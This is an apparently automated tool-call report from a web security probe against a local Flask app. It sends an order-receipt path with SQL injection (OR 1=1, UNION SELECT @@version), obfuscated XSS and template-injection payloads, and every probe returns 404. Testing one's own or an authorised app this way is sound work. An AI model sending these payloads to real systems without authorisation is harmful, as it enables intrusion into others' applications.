# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4
- **Identifier**: injection_probe_order_receipt_
- **Call ID**: 3KUNiaDAWM6joe0gM7eQFbMuJiT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32787
concurrent: 5
delay-seconds: 0
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.asnDIw.8TnEdVdCFSeLyxk3cz9x-RwhI-k'
https: auto
max-body-size: 8192
method: GET
paths: |-
    /order/300123/receipt
    /order/300123/receipt
    /order/300123'/receipt
    /order/300123'%20OR%201=1--%20/receipt
    /order/300123'%20UNION%20SELECT%20NULL,NULL,%40%40version--%20/receipt
    /order/300123/<scr%20ipt>alert(1)</scr%20ipt>/receipt
    /order/300123/{{7*7}}/receipt
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 7
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/7] /order/300123'/receipt -> Status: 404, Size: 207 bytes
[info] [5/7] /order/300123'%20UNION%20SELECT%20NULL,NULL,%40%40version--%20/receipt -> Status: 404, Size: 207 bytes
[info] [4/7] /order/300123'%20OR%201=1--%20/receipt -> Status: 404, Size: 207 bytes
[info] [1/7] /order/300123/receipt -> Status: 200, Size: 897 bytes
[info] [6/7] /order/300123/<scr%20ipt>alert(1)</scr%20ipt>/receipt -> Status: 404, Size: 207 bytes
[info] [2/7] /order/300123/receipt -> Status: 200, Size: 897 bytes
[info] [7/7] /order/300123/{{7*7}}/receipt -> Status: 404, Size: 207 bytes
[info] === Batch Request Summary ===
[info] Total: 7, Success: 7, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-172666700.txt
[info] === Batch HTTP Request Results ===
Total Requests: 7
Successful: 7
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /order/300123'/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 04:58:35 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #5 ---
Path: /order/300123'%20UNION%20SELECT%20NULL,NULL,%40%40version--%20/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 04:58:35 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #4 ---
Path: /order/300123'%20OR%201=1--%20/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 04:58:35 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #1 ---
Path: /order/300123/receipt
Status: 200
Size: 897 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 04:58:35 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Length: 897

<!-- receipt.html -->
<div class="modal-header bg-dark text-white">
    <h5 class="modal-title" id="receiptModalLabel">Receipt</h5>
    <button type="button" class="close text-white" data-dismiss="modal" aria-label="Close">
        <span aria-hidden="true">&times;</span>
    </button>
</div>
<div class="modal-body bg-dark text-white">
    <div class="container">
        <div class="row">
            <div class="col">
                <p><strong>Order ID:</strong> 300123</p>
                <hr style="border-color: #ffffff;"> 
                <code class="text-white">Lorem ipsum dolor sit amet consectetur adipiscing elit gravida nostra, litora quam dictumst tristique diam ultricies pretium tincidunt. </code>
            </div>
        </div>
    </div>
</div>
<div class="modal-footer bg-dark">
    <button type="button" class="btn btn-secondary" data-dismiss="modal">Close</button>
</div>

--- Request #6 ---
Path: /order/300123/<scr%20ipt>alert(1)</scr%20ipt>/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 04:58:35 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #2 ---
Path: /order/300123/receipt
Status: 200
Size: 897 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 04:58:35 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Length: 897

<!-- receipt.html -->
<div class="modal-header bg-dark text-white">
    <h5 class="modal-title" id="receiptModalLabel">Receipt</h5>
    <button type="button" class="close text-white" data-dismiss="modal" aria-label="Close">
        <span aria-hidden="true">&times;</span>
    </button>
</div>
<div class="modal-body bg-dark text-white">
    <div class="container">
        <div class="row">
            <div class="col">
                <p><strong>Order ID:</strong> 300123</p>
                <hr style="border-color: #ffffff;"> 
                <code class="text-white">Lorem ipsum dolor sit amet consectetur adipiscing elit gravida nostra, litora quam dictumst tristique diam ultricies pretium tincidunt. </code>
            </div>
        </div>
    </div>
</div>
<div class="modal-footer bg-dark">
    <button type="button" class="btn btn-secondary" data-dismiss="modal">Close</button>
</div>

--- Request #7 ---
Path: /order/300123/{{7*7}}/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Mon, 07 Dec 2026 04:58:35 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /order/300123'/receipt                             404      207       
[info] 5      /order/300123'%20UNION%20SELECT%20NULL,NULL,%...   404      207       
[info] 4      /order/300123'%20OR%201=1--%20/receipt             404      207       
[info] 1      /order/300123/receipt                              200      897       
[info] 6      /order/300123/<scr%20ipt>alert(1)</scr%20ipt>...   404      207       
[info] 2      /order/300123/receipt                              200      897       
[info] 7      /order/300123/{{7*7}}/receipt                      404      207       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
